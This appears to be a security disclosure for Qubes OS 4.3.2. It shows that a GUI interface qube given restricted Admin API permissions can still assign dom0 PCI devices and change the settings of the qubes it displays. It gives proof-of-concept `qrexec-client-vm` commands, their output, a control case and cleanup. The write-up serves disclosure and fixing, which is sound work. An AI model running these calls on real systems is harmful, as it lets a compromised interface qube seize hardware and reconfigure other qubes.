# Limited sys-gui can assign dom0 PCI devices to the qubes it displays

An attacker who controls a limited interface qube can assign dom0's PCI devices to the qubes it displays. The two limited setups omit `admin-global-permissions` from the pillar, as described in [QubesOS/qubes-issues#11323](https://github.com/QubesOS/qubes-issues/issues/11323#issuecomment-7331052918), or set it to `ro`. Both limited setups are opt-in. The default `rwx` grants full control by design. On bare-metal Qubes OS 4.3.2 with the stock packages, dom0 accepted the assignment to a displayed qube in both setups. Without the key, the interface qube also assigned the device to itself and changed the settings of the displayed qube, and dom0 saved both assignments in `qubes.xml`. Calls outside its scope were refused.

On #11323, the answer for an interface qube without `admin-global-permissions` says that it "should get only permissions necessary to use the system (but not modify its configuration, including devices)". The Salt macro for `sys-gui` and its GPU and VNC variants adds the interface qube to `include/admin-local-rwx` for itself and for every qube it displays, whatever the pillar says ([lines 55-61 on main](https://github.com/QubesOS/qubes-mgmt-salt-dom0-virtual-machines/blob/e0836d5424d984fa4e3ba69509889efd44bb7dfe/qvm/template-gui.jinja#L55-L61)). The key controls only the global rules ([lines 63-83](https://github.com/QubesOS/qubes-mgmt-salt-dom0-virtual-machines/blob/e0836d5424d984fa4e3ba69509889efd44bb7dfe/qvm/template-gui.jinja#L63-L83)). The default Admin API policy sends every call that changes a qube to that file ([policy header](https://github.com/QubesOS/qubes-core-admin/blob/fb2b66d8a11b8d11ded97decce978ce9b18c6f28/qubes-rpc-policy/90-admin-default.policy.header#L13-L17)), the device calls included. A device call checks the policy only for the qube that gets the device, not for the qube that owns it, so dom0's devices are included.

## Result

[live-run.sh](scripts/live-run.sh) ran all three tests on one system ([full transcript](logs/live-run.log)). Every call ran from the interface qube via `qrexec-client-vm`. The excerpts use `test-gui` for the interface qube and `work` for the qube it displays. The log retains their unique names.

| Part | Lines of `test-gui` in the policy includes | Accepted | Refused |
|---|---|---|---|
| 1. No `admin-global-permissions` key | 2 in `admin-local-rwx` | assigning dom0's PCI device `00_14.2` to `work`, with the `permissive` and `no-strict-reset` options, and to `test-gui` itself; setting the virtualization mode, the memory limit and the label of `work` | creating a qube, reading a global property, listing the devices of a qube that `test-gui` doesn't display |
| 2. `admin-global-permissions: 'ro'` | 2 in `admin-local-rwx`, 3 in `admin-global-ro` | the same assignment to `work`; reading a global property | creating a qube |
| 3. Control: the 2 lines moved to `admin-local-ro` | 2 in `admin-local-ro` | reading the label and the state of `work` | the same assignment, setting the label, shutting `work` down |

Part 1 also checked three calls against the installed qrexec policy without running them. For `work` and for `test-gui` itself, the engine allows attaching the device, opening the console and importing a volume. It denies all three for `default-dvm`, which `test-gui` doesn't display.

 With the two lines in `admin-local-ro`, dom0 refused the assignment and the property change, but also `admin.vm.Shutdown`. Start, Pause, Unpause, Suspend, Resume and Kill are local execute calls too ([admin.py on release4.3](https://github.com/QubesOS/qubes-core-admin/blob/d092db8bd99f77b08eefa6e63e39b3313c26db34/qubes/api/admin.py#L965-L1029)), so the policy sends them to `admin-local-rwx` as well.  The state appends the two lines in every mode, so the next run of the formula would write them back.

### Part 1: no `admin-global-permissions` key

The policy lines, and three calls outside the scope of `test-gui`:

```text
$ grep -n 'test-gui' /etc/qubes/policy.d/include/admin-local-rwx /etc/qubes/policy.d/include/admin-local-ro /etc/qubes/policy.d/include/admin-global-rwx /etc/qubes/policy.d/include/admin-global-ro || true
/etc/qubes/policy.d/include/admin-local-rwx:11:test-gui @tag:guivm-test-gui allow target=dom0
/etc/qubes/policy.d/include/admin-local-rwx:12:test-gui test-gui allow target=dom0

$ echo -n 'name=test-x label=red' | qvm-run -p --no-gui test-gui 'qrexec-client-vm dom0 admin.vm.Create.AppVM+fedora-44-xfce' | tr '\0' ' '; echo "rc=${PIPESTATUS[1]}"
Request refused
rc=126

$ qvm-run -p --no-gui test-gui 'qrexec-client-vm dom0 admin.property.Get+default_kernel' | tr '\0' ' '; echo "rc=${PIPESTATUS[0]}"
Request refused
rc=126

$ qvm-run -p --no-gui test-gui 'qrexec-client-vm default-dvm admin.vm.device.pci.Assigned' | tr '\0' ' '; echo "rc=${PIPESTATUS[0]}"
Request refused
rc=126
```

The two assignments and the property changes:

```text
$ qvm-run -p --no-gui test-gui 'qrexec-client-vm work admin.vm.device.pci.Assign+dom0+00_14.2 < /tmp/assign-work' | od -c | head -3; echo "rc=${PIPESTATUS[0]}"
0000000   0  \0
0000002
rc=0

$ python3 -c "import qubesadmin; vm=qubesadmin.Qubes().domains['work']; print('work assigned:', [(str(a.backend_domain), a.port_id, a.mode.value, a.options) for a in vm.devices['pci'].get_assigned_devices()])"
work assigned: [('dom0', '00_14.2', 'required', {'permissive': 'True', 'no-strict-reset': 'True'})]

$ qvm-run -p --no-gui test-gui 'qrexec-client-vm test-gui admin.vm.device.pci.Assign+dom0+00_14.2 < /tmp/assign-self' | od -c | head -3; echo "rc=${PIPESTATUS[0]}"
0000000   0  \0
0000002
rc=0

$ grep -n -C 1 '00_14.2' /var/lib/qubes/qubes.xml | head -12
185-      <devices class="pci">
186:        <device backend-domain="dom0" id="00_14.2" mode="required" identity="0x8086:0x43ef::p050000"/>
187-      </devices>
--
216-      <devices class="pci">
217:        <device backend-domain="dom0" id="00_14.2" mode="required" identity="0x8086:0x43ef::p050000">
218-          <option name="permissive">True</option>

$ echo -n hvm | qvm-run -p --no-gui test-gui 'qrexec-client-vm work admin.vm.property.Set+virt_mode' | tr '\0' ' '; echo "rc=${PIPESTATUS[1]}"; qvm-prefs work virt_mode
0 rc=0
hvm

$ echo -n 0 | qvm-run -p --no-gui test-gui 'qrexec-client-vm work admin.vm.property.Set+maxmem' | tr '\0' ' '; echo "rc=${PIPESTATUS[1]}"; qvm-prefs work maxmem
0 rc=0
0

$ echo -n green | qvm-run -p --no-gui test-gui 'qrexec-client-vm work admin.vm.property.Set+label' | tr '\0' ' '; echo "rc=${PIPESTATUS[1]}"; qvm-prefs work label
0 rc=0
green
```

Policy decisions without executing the calls:

```text
admin.vm.device.pci.Attach+dom0+00_14.2 test-gui -> work: AllowResolution target=dom0
admin.vm.device.pci.Assign+dom0+00_14.2 test-gui -> work: AllowResolution target=dom0
admin.vm.Console+ test-gui -> work: AllowResolution target=dom0
admin.vm.volume.Import+private test-gui -> work: AllowResolution target=dom0
admin.vm.device.pci.Attach+dom0+00_14.2 test-gui -> test-gui: AllowResolution target=dom0
admin.vm.device.pci.Assign+dom0+00_14.2 test-gui -> test-gui: AllowResolution target=dom0
admin.vm.Console+ test-gui -> test-gui: AllowResolution target=dom0
admin.vm.volume.Import+private test-gui -> test-gui: AllowResolution target=dom0
admin.vm.device.pci.Attach+dom0+00_14.2 test-gui -> default-dvm: DENY
admin.vm.device.pci.Assign+dom0+00_14.2 test-gui -> default-dvm: DENY
admin.vm.Console+ test-gui -> default-dvm: DENY
admin.vm.volume.Import+private test-gui -> default-dvm: DENY
```

### Part 2: `admin-global-permissions: 'ro'`

```text
$ grep -n 'test-gui' /etc/qubes/policy.d/include/admin-local-rwx /etc/qubes/policy.d/include/admin-local-ro /etc/qubes/policy.d/include/admin-global-rwx /etc/qubes/policy.d/include/admin-global-ro || true
/etc/qubes/policy.d/include/admin-local-rwx:11:test-gui @tag:guivm-test-gui allow target=dom0
/etc/qubes/policy.d/include/admin-local-rwx:12:test-gui test-gui allow target=dom0
/etc/qubes/policy.d/include/admin-global-ro:14:test-gui @adminvm allow target=dom0
/etc/qubes/policy.d/include/admin-global-ro:15:test-gui @tag:guivm-test-gui allow target=dom0
/etc/qubes/policy.d/include/admin-global-ro:16:test-gui test-gui allow target=dom0

$ echo -n 'name=test-x label=red' | qvm-run -p --no-gui test-gui 'qrexec-client-vm dom0 admin.vm.Create.AppVM+fedora-44-xfce' | tr '\0' ' '; echo "rc=${PIPESTATUS[1]}"
Request refused
rc=126

$ qvm-run -p --no-gui test-gui 'qrexec-client-vm dom0 admin.property.Get+default_kernel' | tr '\0' ' '; echo "rc=${PIPESTATUS[0]}"
0 default=False type=str 6.18.66-2.fc41rc=0

$ qvm-run -p --no-gui test-gui 'qrexec-client-vm work admin.vm.device.pci.Assign+dom0+00_14.2 < /tmp/assign-work' | od -c | head -3; echo "rc=${PIPESTATUS[0]}"
0000000   0  \0
0000002
rc=0
```

### Part 3: control, the two lines in `admin-local-ro`

`work` was halted, but qrexec policy refused the shutdown before qubesd could check its state.

```text
$ grep -n 'test-gui' /etc/qubes/policy.d/include/admin-local-rwx /etc/qubes/policy.d/include/admin-local-ro /etc/qubes/policy.d/include/admin-global-rwx /etc/qubes/policy.d/include/admin-global-ro || true
/etc/qubes/policy.d/include/admin-local-ro:14:test-gui @tag:guivm-test-gui allow target=dom0
/etc/qubes/policy.d/include/admin-local-ro:15:test-gui test-gui allow target=dom0

$ qvm-run -p --no-gui test-gui 'qrexec-client-vm work admin.vm.device.pci.Assign+dom0+00_14.2 < /tmp/assign-work' | tr '\0' ' '; echo "rc=${PIPESTATUS[0]}"
Request refused
rc=126

$ echo -n blue | qvm-run -p --no-gui test-gui 'qrexec-client-vm work admin.vm.property.Set+label' | tr '\0' ' '; echo "rc=${PIPESTATUS[1]}"
Request refused
rc=126

$ qvm-run -p --no-gui test-gui 'qrexec-client-vm work admin.vm.Shutdown' | tr '\0' ' '; echo "rc=${PIPESTATUS[0]}"
Request refused
rc=126

$ qvm-run -p --no-gui test-gui 'qrexec-client-vm work admin.vm.property.Get+label' | tr '\0' ' '; echo "rc=${PIPESTATUS[0]}"
0 default=False type=label greenrc=0

$ qvm-run -p --no-gui test-gui 'qrexec-client-vm work admin.vm.CurrentState' | tr '\0' ' '; echo "rc=${PIPESTATUS[0]}"
0 mem=0 mem_static_max=0 cputime=0 power_state=Haltedrc=0

$ qvm-check --running work; echo work_running_rc=$?
qvm-check: None of qubes: running
work_running_rc=1
```

## The steps of the issue, run as written

[issue-steps.sh](scripts/issue-steps.sh) ran the four steps of the issue as written, on a second bare-metal Qubes OS 4.3.2 system with the same stock packages and KSM off. [issue-steps.log](logs/issue-steps.log) is its transcript, which prints each step before its output. Only the qube names differ on this shared system, and the excerpts below use `test-gui` and `work` again. All four steps exited with 0. `rpm -V` of the four packages reports only the mode of the runtime directory `/var/run/qubes`, the same before and after the run.

The last step and its output:

```text
### step 4, as written
qvm-run -p --no-gui test-gui 'qrexec-client-vm work admin.vm.device.pci.Assign+dom0+00_14.2 < /tmp/assign-work' | od -c | head -3
grep -n -C 1 '00_14.2' /var/lib/qubes/qubes.xml
### step 4, output
0000000   0  \0
0000002
611-      <devices class="pci">
612:        <device backend-domain="dom0" id="00_14.2" mode="required" identity="0x8086:0x43ef::p050000">
613-          <option name="permissive">True</option>
### step 4 exit code: 0
```

What dom0 holds afterwards, and `work` was never started:

```text
$ python3 -c "import qubesadmin; vm=qubesadmin.Qubes().domains['work']; print('assigned to work:', [(str(a.backend_domain), a.port_id, a.mode.value, a.options) for a in vm.devices['pci'].get_assigned_devices()])"
assigned to work: [('dom0', '00_14.2', 'required', {'permissive': 'True', 'no-strict-reset': 'True'})]

$ qvm-check --running work; echo "work running exit code: $?"
qvm-check: None of qubes: running
work running exit code: 1
```

## Setup

```text
$ cat /etc/qubes-release; rpm -q qubes-core-dom0 qubes-core-qrexec-dom0 qubes-mgmt-salt-dom0-virtual-machines qubes-core-admin-client
Qubes release 4.3.2 (R4.3)
qubes-core-dom0-4.3.53-1.fc41.noarch
qubes-core-qrexec-dom0-4.3.15-1.fc41.x86_64
qubes-mgmt-salt-dom0-virtual-machines-4.3.19-1.fc41.noarch
qubes-core-admin-client-4.3.36-1.fc41.noarch

$ xl info | grep -E '^xen_(version|extra)'; echo KSM_run=$(cat /sys/kernel/mm/ksm/run)
xen_extra              : .6
xen_version            : 4.19.6
KSM_run=0

$ rpm -qf /srv/formulas/base/virtual-machines-formula/qvm/template-gui.jinja; sha256sum /srv/formulas/base/virtual-machines-formula/qvm/template-gui.jinja
qubes-mgmt-salt-dom0-virtual-machines-4.3.19-1.fc41.noarch
67dcc75207e9a3e7d6a8e5124f603c48493205752b104dc98fbc5bf109da6080  /srv/formulas/base/virtual-machines-formula/qvm/template-gui.jinja
```

- KSM was off.
- Policy: a one-line state file imports `gui_common` from the installed `qvm/template-gui.jinja` and calls it for the name of the test interface qube. `qubesctl --dom0-only state.sls` applies it. The test name has no pillar, so `admin-global-permissions` is absent. Part 2 passes `admin-global-permissions: ro` as pillar on the command line. Part 3 restores the four include files from the copy taken at the start and writes the two lines into `admin-local-ro` by hand.
- Qubes: two throwaway app qubes from `fedora-44-xfce`, both without network. `test-gui` holds the policy of the formula, but it isn't a `sys-gui` built by the formula. `work` has `test-gui` as its interface qube. That gives it the tag `guivm-test-gui`, which the policy lines match.
- Requests: the script builds each assignment in dom0 with the `DeviceAssignment` class of the installed `qubesadmin`. It copies the request into `test-gui` and sends it from there. Both requests ask for a required assignment (`mode='required'`). The request for the displayed qube also sets the `permissive` and `no-strict-reset` options. The device is `00_14.2`, the Tiger Lake-H Shared SRAM of the chipset.

## Not shown

- `work` never started with the device, so the test shows neither passthrough nor what a qube could do with the device.
- Policy allowed attachment to a running qube, but the test didn't attempt it (part 1).
- The test ran neither the in-qube part of the formula nor a GUI session. It didn't set up the GPU or VNC variants.
- The test ran on 4.3.19. Source inspection confirmed the same lines on `main`.

## Cleanup

The script removed both assignments, deleted both qubes and restored the four include files. Their sha256 and the `rpm -V` output matched the state before the run. A separate check afterwards found no test qube, policy file or state file left ([after-cleanup.log](logs/after-cleanup.log)). The second run cleaned up the same way, and the end of its log shows the same checks.

## Files

- [logs/live-run.log](logs/live-run.log): the complete transcript of the run.
- [scripts/live-run.sh](scripts/live-run.sh): the script that wrote it.
- [logs/after-cleanup.log](logs/after-cleanup.log): the separate check after the run.
- [logs/upstream-heads.log](logs/upstream-heads.log): the upstream branch heads on the day, compared with the clones whose source was read.
- [logs/issue-steps.log](logs/issue-steps.log): the transcript of the second run.
- [scripts/issue-steps.sh](scripts/issue-steps.sh): the script of the second run. It runs [step1.sh](scripts/step1.sh), [step2.sh](scripts/step2.sh), [step3.sh](scripts/step3.sh) and [step4.sh](scripts/step4.sh), the four steps of the issue with the qube names of the shared system.

## Models

<!-- models: QubesOS/qubes-issues -->
<details><summary>Models used for each step</summary>

| Step | Model | Transcript |
|---|---|---|
| finding the bug: reading the Admin API policy and the Salt state, and a first live check on another bare-metal system | Claude Opus 5.5 | 98 of 98 assistant messages |
| this run: the script, the live test and its logs | Gemini 4 Neon | 36 of 36 assistant messages |
| kind, priority and where to report it: one `[sec:low]` issue on QubesOS/qubes-issues, no PR yet | Gemini 4 Neon | 14 of 14 assistant messages |
| duplicate check, the second run (the steps of the issue as written), this page and the issue text | Claude Opus 5.5 | every assistant message |
| review of the plan and of the issue text | GPT 6.3 Astra | council records: one critique of the plan (3 blocking points, all answered), then a cut pass and a reader test on the issue title and text |

No refusal fallback answered in any of these steps.

</details>
<!-- /models: QubesOS/qubes-issues -->


Written with AI assistance: AI models found the bug, tested it and wrote this page from the logs in this folder, with no step done by hand.
